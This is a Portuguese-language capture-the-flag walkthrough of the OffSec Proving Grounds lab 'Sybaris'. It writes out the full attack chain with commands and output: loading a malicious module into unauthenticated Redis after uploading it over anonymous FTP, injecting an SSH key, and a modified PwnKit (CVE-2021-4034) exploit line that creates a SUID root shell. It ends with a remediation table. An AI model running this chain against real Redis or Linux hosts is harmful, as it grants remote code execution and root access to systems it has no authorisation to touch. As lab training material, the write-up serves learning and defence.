---
tags: [pentest, ctf, writeup, offsec, redis]
alvo: "192.168.108.93"
hostname: ""
plataforma: "OffSec Proving Grounds Practice"
servico: "Redis 5.0.9 unauthenticated + FTP anonymous"
cve: "CVE-2021-4034"
nivel: "Easy"
status: "rooted"
data: "2026-09-28"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Sybaris (192.168.108.93)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `module.so` (módulo Redis compilado de n0b0dyCN/RedisModules-ExecuteCommand), `cve-2021-4034-suid-bash.c` (exploit PwnKit modificado para criar SUID bash).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 4 portas: FTP/21, SSH/22, HTTP/80, Redis/6379
  → FTP anônimo com /pub gravável + Redis sem autenticação (roda como pablo)
    → Compilar módulo Redis (system.exec) → upload via FTP → MODULE LOAD /var/ftp/pub/module.so
      → RCE como pablo → injetar chave SSH → shell SSH estável
        → CVE-2021-4034 (pkexec PwnKit) → SUID bash → root
```

**Resumo executivo:** A máquina expõe Redis sem autenticação e FTP anônimo com diretório gravável. O Redis roda como o usuário `pablo` mas não tem acesso de escrita ao webroot. A combinação correta é: compilar um módulo Redis que fornece `system.exec`, fazer upload via FTP anônimo para `/var/ftp/pub/` e carregá-lo no Redis com `MODULE LOAD` — obtendo RCE como pablo. A escalação usa o PwnKit (CVE-2021-4034): o `pkexec` versão 0.112 é vulnerável, e o exploit cria uma bash SUID para acesso root.

---

## Como pensar neste alvo

- **Observação inicial:** Redis sem autenticação (porta 6379) e FTP anônimo com diretório `pub` world-writable (`drwxrwxrwx`). Combinação incomum e suspeita.
- **Restrição:** O Redis roda como pablo (UID 1000), mas pablo **não tem permissão de escrita** em `/var/www/html` nem em `/var/spool/cron`. As técnicas clássicas de Redis (webshell, cron, SSH keys via `config set dir`) foram bloqueadas porque `/home/pablo/.ssh` não existia e o Redis não conseguia criar diretórios.
- **Pergunta ofensiva:** "Se o Redis não pode escrever nos diretórios padrão de exploração, existe outra forma de executar código através dele?"
- **Hipótese:** Redis 5.0+ suporta `MODULE LOAD`. Se eu compilar um módulo `.so` que oferece `system.exec` e colocá-lo num local que o Redis possa ler (como `/var/ftp/pub/`), posso obter RCE sem precisar escrever no webroot.
- **Teste → resultado:** Upload do `module.so` via FTP anônimo para `/var/ftp/pub/` → `MODULE LOAD /var/ftp/pub/module.so` retornou `OK` → `system.exec "id"` confirmou `uid=1000(pablo)`.

---

## Conceitos para iniciante total

### Redis sem autenticação

- **O que é:** Redis é um banco de dados em memória (chave-valor) muito usado para cache e filas. Por padrão, não exige senha — qualquer cliente que alcance a porta 6379 tem acesso total.
- **Por que o bug existe:** Administradores configuram Redis para rodar apenas em loopback (127.0.0.1) e esquecem de adicionar senha quando expõem na rede. Ou simplesmente não configuram `requirepass` no `redis.conf`.
- **Efeito prático:** O atacante pode ler/escrever dados, alterar configurações (`CONFIG SET`) e, mais criticamente, usar `MODULE LOAD` para carregar código nativo (`.so`) — o que equivale a RCE.
- **Analogia:** É como deixar um cofre destrancado: qualquer um que entre no prédio pode abrir e colocar ou tirar o que quiser.

### Redis MODULE LOAD (RCE via módulo nativo)

- **O que é:** Redis 4.0+ permite carregar extensões em C compiladas como bibliotecas compartilhadas (`.so`). Esses módulos adicionam novos comandos ao Redis.
- **Por que o bug existe:** O comando `MODULE LOAD /caminho/arquivo.so` não exige autenticação (se o Redis não tiver senha) e executa o código do módulo com as permissões do processo Redis.
- **Efeito prático:** Um módulo malicioso pode expor um comando como `system.exec "comando"` que executa shell commands como o usuário que roda o Redis.
- **Analogia:** É como instalar um plugin num sistema sem restrição — o plugin pode fazer tudo que o sistema pode.

### FTP anônimo com diretório gravável

- **O que é:** O FTP anônimo permite login sem credenciais (`user: anonymous`, `password: qualquer coisa`). Quando o diretório tem permissão `rwxrwxrwx`, qualquer um pode fazer upload de arquivos.
- **Por que o bug existe:** Configuração padrão do vsftpd com `anon_upload_enable=YES` e diretório com permissão excessiva — comum em servidores de distribuição pública de arquivos mal configurados.
- **Efeito prático:** O atacante pode colocar qualquer arquivo (inclusive um `.so` malicioso) no servidor, que outros serviços (como Redis) podem então ler e executar.

### CVE-2021-4034 — PwnKit (pkexec Local Privilege Escalation)

- **O que é:** Vulnerabilidade no `pkexec` (parte do polkit/PolicyKit), utilitário presente em praticamente todas as distribuições Linux. Permite a qualquer usuário local escalar para root.
- **Por que o bug existe:** `pkexec` não valida corretamente o `argv[0]` quando `argc == 0`. Um atacante pode manipular as variáveis de ambiente (`GCONV_PATH`, `CHARSET`) para forçar o carregamento de uma biblioteca maliciosa como root durante a inicialização do processo.
- **Efeito prático:** Qualquer usuário local (sem sudo, sem SUID) executa código como root. Afeta `pkexec` versões anteriores a 0.120.
- **Analogia:** É como uma porta dos fundos num prédio seguro — o segurança não verifica quem entra por ela.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.108.93` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | Nenhum necessário |
| Ferramentas usadas | `nmap`, `redis-cli`, `lftp`, `gcc`, `make`, `ssh`, `scp`, `nc` |
| Repositório do módulo Redis | `https://github.com/n0b0dyCN/RedisModules-ExecuteCommand` |
| Exploit CVE-2021-4034 | `https://github.com/arthepsy/CVE-2021-4034` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir quais serviços estão expostos.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.108.93
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
6379/tcp open  redis
```

**O que observar:** 4 portas — FTP (21), SSH (22), HTTP (80) e Redis (6379). A combinação FTP + Redis é imediatamente suspeita: FTP anônimo pode ser gravável, e Redis sem auth é vetor clássico de RCE.

**Decisão tomada:** Prosseguir para scan detalhado nas 4 portas.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p21,22,80,6379 -sC -sV -oN /tmp/nmap_192.168.108.93.txt 192.168.108.93
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 0        0               6 Apr 01  2020 pub [NSE: writeable]
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.6 ((CentOS) PHP/7.3.22)
| http-robots.txt: 11 disallowed entries
| /config/ /system/ /themes/ /vendor/ /cache/
|_/changelog.txt /composer.json /composer.lock /composer.phar /search/ /admin/
|_http-generator: HTMLy v2.7.5
|_http-title: Sybaris - Just another HTMLy blog
6379/tcp open  redis   Redis key-value store 5.0.9
```

**O que observar:**
- FTP anônimo com `/pub` **world-writable** (`drwxrwxrwx`) — upload irrestrito
- HTMLy v2.7.5 no Apache — CMS baseado em arquivos (sem banco de dados)
- Redis 5.0.9 **sem autenticação** — confirmado pelo scan
- CentOS com kernel antigo → potencial para kernel/polkit exploits

**Decisão tomada:** Verificar Redis sem auth e enumerar FTP. O Redis é o vetor prioritário.

---

## Fase 2 — Enumeração Web/Serviço

### Redis — Confirmar acesso sem autenticação

```bash
redis-cli -h 192.168.108.93 ping
redis-cli -h 192.168.108.93 info server | head -5
```

**Saída obtida:**

```
PONG
# Server
redis_version:5.0.9
config_file:/etc/redis/redis.conf
executable:/usr/local/bin/redis-server
```

Redis completamente acessível sem senha.

### Identificar usuário do processo Redis

```bash
redis-cli -h 192.168.108.93 config set dir /home/pablo
redis-cli -h 192.168.108.93 save
```

**Saída:** `OK` em ambos os comandos — o Redis consegue escrever em `/home/pablo`, confirmando que **roda como o usuário pablo** (UID 1000).

### Verificar diretórios graváveis pelo Redis

```bash
for d in /var/www/html /var/spool/cron /root/.ssh /home/pablo; do
  redis-cli -h 192.168.108.93 config set dir $d 2>&1
  redis-cli -h 192.168.108.93 save 2>&1
done
```

**Resultado:**

| Diretório | Gravável? |
|---|---|
| `/var/www/html` | ❌ ERR (redis não é apache) |
| `/var/spool/cron` | ❌ Permission denied |
| `/root/.ssh` | ❌ Permission denied |
| `/home/pablo` | ✅ OK |
| `/var/ftp/pub` | ✅ OK |
| `/tmp` | ✅ OK |

**Conclusão:** As técnicas clássicas de Redis (webshell no webroot, cron job, SSH keys direto) estão bloqueadas. O caminho é via **MODULE LOAD**.

### FTP anônimo

```bash
lftp -e "ls -la; ls -la pub/; quit" ftp://anonymous:anonymous@192.168.108.93
```

**Saída obtida:**

```
drwxrwxrwx    2 0        0              17 Sep 04  2020 pub
```

Diretório `/pub` world-writable: qualquer cliente pode fazer upload. O Redis consegue ler de `/var/ftp/pub` (testado via `config set dir`).

**Decisão tomada:** Combinar FTP (upload do módulo `.so`) + Redis (MODULE LOAD) para obter RCE.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

O Redis 4.0+ suporta `MODULE LOAD` para carregar bibliotecas C que adicionam novos comandos. O repositório `n0b0dyCN/RedisModules-ExecuteCommand` fornece um módulo que expõe o comando `system.exec "cmd"`.

**Condições necessárias (ambas satisfeitas):**
1. Redis sem autenticação ✅
2. Caminho gravável acessível ao Redis para colocar o `.so` ✅ (via FTP → `/var/ftp/pub/`)

### Compilar o módulo Redis

```bash
git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand /tmp/RedisModules-ExecuteCommand
```

O código-fonte tem um bug (falta `#include <string.h>` e `<arpa/inet.h>`). Corrigir antes de compilar:

```bash
sed -i '11i #include <string.h>\n#include <arpa/inet.h>' /tmp/RedisModules-ExecuteCommand/src/module.c
cd /tmp/RedisModules-ExecuteCommand && make
cp src/module.so /tmp/module.so
```

**Saída obtida:**

```
ld -o module.so module.o -shared -Bsymbolic -L../rmutil -lrmutil -lc
cp ./src/module.so .
-rwxr-xr-x 1 root root 47968 ... src/module.so
```

### Upload do módulo via FTP anônimo

```bash
lftp -e "cd pub; put /tmp/module.so; ls; quit" ftp://anonymous:anonymous@192.168.108.93
```

**Saída obtida:**

```
-rw-rw-rw-    1 14       50          47968 Sep 28 23:46 module.so
```

O módulo agora está em `/var/ftp/pub/module.so` no servidor alvo.

### Carregar módulo no Redis e confirmar RCE

```bash
redis-cli -h 192.168.108.93 MODULE LOAD /var/ftp/pub/module.so
redis-cli -h 192.168.108.93 system.exec "id"
```

**Saída obtida:**

```
OK
"uid=1000(pablo) gid=1000(pablo) groups=1000(pablo)\n"
```

**RCE confirmado como pablo.**

### Obter shell SSH estável

O firewall do alvo bloqueia reverse shells diretos. A alternativa: usar `system.exec` para criar `.ssh/authorized_keys` com nossa chave pública.

```bash
# Gerar par de chaves SSH
ssh-keygen -t rsa -b 2048 -f /tmp/redis_id_rsa -N "" -q

# Criar diretório .ssh e injetar chave pública
redis-cli -h 192.168.108.93 system.exec "mkdir -p /home/pablo/.ssh && chmod 700 /home/pablo/.ssh"

PUBKEY=$(cat /tmp/redis_id_rsa.pub)
redis-cli -h 192.168.108.93 system.exec "echo '$PUBKEY' > /home/pablo/.ssh/authorized_keys && chmod 600 /home/pablo/.ssh/authorized_keys"

# Conectar via SSH
ssh -i /tmp/redis_id_rsa -o StrictHostKeyChecking=no pablo@192.168.108.93 "id"
```

**Saída obtida:**

```
uid=1000(pablo) gid=1000(pablo) grupos=1000(pablo)
```

Shell SSH estável obtido como pablo.

---

## Fase 4 — Pós-exploração

```bash
ssh -i /tmp/redis_id_rsa pablo@192.168.108.93
```

**Reconhecimento imediato:**

```bash
id && whoami && hostname
cat /home/pablo/local.txt
cat /etc/passwd | grep -v nologin | grep -v false
pkexec --version
```

**Saída obtida:**

```
uid=1000(pablo) gid=1000(pablo) grupos=1000(pablo)
pablo
sybaris

root:x:0:0:root:/root:/bin/bash
pablo:x:1000:1000::/home/pablo:/bin/bash

pkexec version 0.112
```

**Flag de usuário:**

```bash
cat /home/pablo/local.txt
```

```
708d1c2062caf8d61f6c2b8e2d55f67a
```

**Observações críticas para privesc:**
- `pkexec` versão `0.112` → vulnerável a CVE-2021-4034 (PwnKit)
- Kernel `3.10.0-1127.19.1.el7.x86_64` (CentOS 7, muito antigo)
- `gcc` disponível na máquina → pode compilar exploits localmente

---

## Fase 5 — Escalação de Privilégios

### Checklist inicial

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null | head -10
getcap -r / 2>/dev/null
cat /etc/crontab
```

`sudo -l` não retornou nada útil. Nenhum binário SUID óbvio. O vetor principal é o pkexec.

### CVE-2021-4034 — PwnKit

**Vetor identificado:** `pkexec version 0.112` (vulnerável; fix na 0.120).

**Exploit utilizado:** versão C de arthepsy — modificada para criar uma bash SUID em `/tmp/rootbash` em vez de abrir shell interativo (necessário porque executamos via SSH sem PTY completa).

**Arquivo:** [`Artefatos/cve-2021-4034-suid-bash.c`](Artefatos/cve-2021-4034-suid-bash.c)

A modificação chave no exploit — trocar a linha que chama `/bin/sh` por:

```c
system("/bin/cp /bin/bash /tmp/rootbash && /bin/chmod +s /tmp/rootbash");
```

**Transferir e compilar no alvo:**

```bash
# No Kali
scp -i /tmp/redis_id_rsa /tmp/cve-4034-suid-bash.c pablo@192.168.108.93:/tmp/

# No alvo (via SSH)
cd /tmp
gcc cve-2021-4034-suid-bash.c -o cve-2021-4034-suid-bash
./cve-2021-4034-suid-bash
```

**Verificar e usar o SUID bash:**

```bash
ls -la /tmp/rootbash
# -rwsr-sr-x 1 root root 964536 ... /tmp/rootbash

/tmp/rootbash -p -c 'id && cat /root/proof.txt'
```

**Saída obtida:**

```
uid=1000(pablo) gid=1000(pablo) euid=0(root) egid=0(root) grupos=0(root),1000(pablo)
0bf52c176c669c7b8dab58d4e9549ad7
```

**Flag de root:**

```
0bf52c176c669c7b8dab58d4e9549ad7
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina** — o ataque é inteiramente via protocolos Redis e FTP, sem HTTP relevante para interceptar.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `redis-cli save` retorna `ERR` em `/var/www/html` | Redis roda como pablo, sem escrita no webroot (dono: apache) | Abandonar webshell via Redis; usar MODULE LOAD |
| `config set dir /var/spool/cron` → `Permission denied` | Cron dir protegido mesmo para pablo | Não é possível injetar crontab via Redis |
| `config set dir /home/pablo/.ssh` → `No such file or directory` | Diretório `.ssh` não existe | Usar `system.exec` pós-RCE para criá-lo |
| `make` falha com `error: implicit declaration of 'strlen'` | Arquivo `module.c` não inclui `<string.h>` e `<arpa/inet.h>` | Adicionar os includes com `sed` antes de compilar |
| Reverse shell `/bin/bash -i >& /dev/tcp/...` timed out | Firewall bloqueia conexões saintes do alvo | Injetar chave SSH via `system.exec` e usar SSH normal |
| `python3 CVE-2021-4034.py` → `bash: python3: comando não encontrado` | CentOS 7 tem apenas Python 2 | Usar versão C do exploit, compilar com `gcc` |
| Exploit C original não escalou (shell caiu) | Shell non-interativo via SSH não mantém o `system("/bin/sh")` | Modificar exploit para criar bash SUID em `/tmp` em vez de shell interativo |
| `system("cp /bin/bash ...")` → `sh: cp: command not found` | Dentro do contexto polkit, PATH não tem `/bin` | Usar caminho absoluto: `/bin/cp` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Redis sem autenticação exposto na rede | `bind 0.0.0.0` sem `requirepass` no `redis.conf` | Definir `requirepass senha_forte` e `bind 127.0.0.1` |
| Redis suporta MODULE LOAD sem restrição | `enable-debug-command` ativo por padrão em versões antigas | Adicionar `enable-module-command no` ou atualizar Redis ≥7.0 |
| FTP anônimo com diretório gravável | `anon_upload_enable=YES` + `chmod 777` no `/pub` | Remover permissão de escrita ou desabilitar FTP anônimo |
| CVE-2021-4034 — pkexec 0.112 | Falha em validar `argv[0]` permite carregar biblioteca arbitrária como root | Atualizar polkit para ≥0.120 ou remover o bit SUID de `pkexec` |

---

## Glossário

- **Redis** — Banco de dados em memória (chave-valor), usado para cache. Sem autenticação configurada, qualquer cliente tem acesso total.
- **MODULE LOAD** — Comando Redis que carrega uma biblioteca C (`.so`) como extensão, adicionando novos comandos ao servidor.
- **system.exec** — Comando fornecido pelo módulo `RedisModules-ExecuteCommand`; executa comandos shell no servidor com as permissões do processo Redis.
- **FTP anônimo** — Login FTP sem credenciais (user: `anonymous`). Se o diretório alvo for gravável, qualquer um pode fazer upload.
- **vsftpd** — Servidor FTP muito comum em Linux (Very Secure FTP Daemon).
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo a partir de uma máquina remota.
- **SUID** — Bit que faz um binário executar com as permissões do seu dono (frequentemente root), independente de quem o executa.
- **CVE-2021-4034 / PwnKit** — Vulnerabilidade crítica no `pkexec` (parte do polkit) que permite escalar para root a partir de qualquer conta local.
- **pkexec** — Parte do polkit (PolicyKit); permite executar programas com privilégios elevados de forma controlada por políticas. Versão 0.112 é vulnerável.
- **polkit** — Framework de autorização para sistemas Linux; define quais usuários podem executar ações privilegiadas.
- **Reverse shell** — O alvo conecta de volta ao atacante, estabelecendo um shell interativo. Pode ser bloqueado por firewalls.
- **Injeção de chave SSH** — Técnica de colocar uma chave pública no `authorized_keys` de um usuário para autenticar sem senha.
- **GTFOBins** — Catálogo de binários Unix que podem ser abusados para escalar privilégios: https://gtfobins.github.io

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Redis confirmado sem autenticação (`ping` → `PONG`)
- [x] Usuário do Redis identificado (escrita em `/home/pablo`)
- [x] FTP anônimo confirmado com diretório gravável
- [x] Técnicas Redis clássicas tentadas e descartadas (webroot, cron, SSH keys)
- [x] Módulo compilado com correção de includes antes do `make`
- [x] Upload via FTP e MODULE LOAD testados antes de prosseguir
- [x] RCE confirmado com `system.exec "id"` antes de escalar
- [x] SSH keys injetadas via `system.exec` para shell estável
- [x] `pkexec --version` verificado pós-shell (0.112 vulnerável)
- [x] Exploit CVE-2021-4034 modificado para contexto não-interativo (SUID bash)
- [x] Caminhos absolutos usados dentro do exploit (`/bin/cp`, `/bin/chmod`)
- [x] Flags lidas e verificadas

---

## Cadeia de exploração resumida

```
nmap -p- → 21/FTP, 22/SSH, 80/HTTP, 6379/Redis
  → Redis sem auth + FTP anônimo /pub gravável
    → Redis roda como pablo (escrita OK em /home/pablo, ERR em /var/www/html)
      → MODULE LOAD bloqueado pelos diretórios sem escrita → usar FTP como ponte
        → git clone RedisModules-ExecuteCommand → make (corrigir includes) → module.so
          → lftp put module.so → ftp://192.168.108.93/pub/
            → redis-cli MODULE LOAD /var/ftp/pub/module.so → OK
              → system.exec "id" → uid=1000(pablo) ✅
                → system.exec mkdir .ssh + echo pubkey → SSH -i redis_id_rsa pablo@alvo
                  → pkexec 0.112 → CVE-2021-4034
                    → gcc exploit.c → ./exploit → /tmp/rootbash SUID
                      → /tmp/rootbash -p -c 'cat /root/proof.txt' → root ✅
```
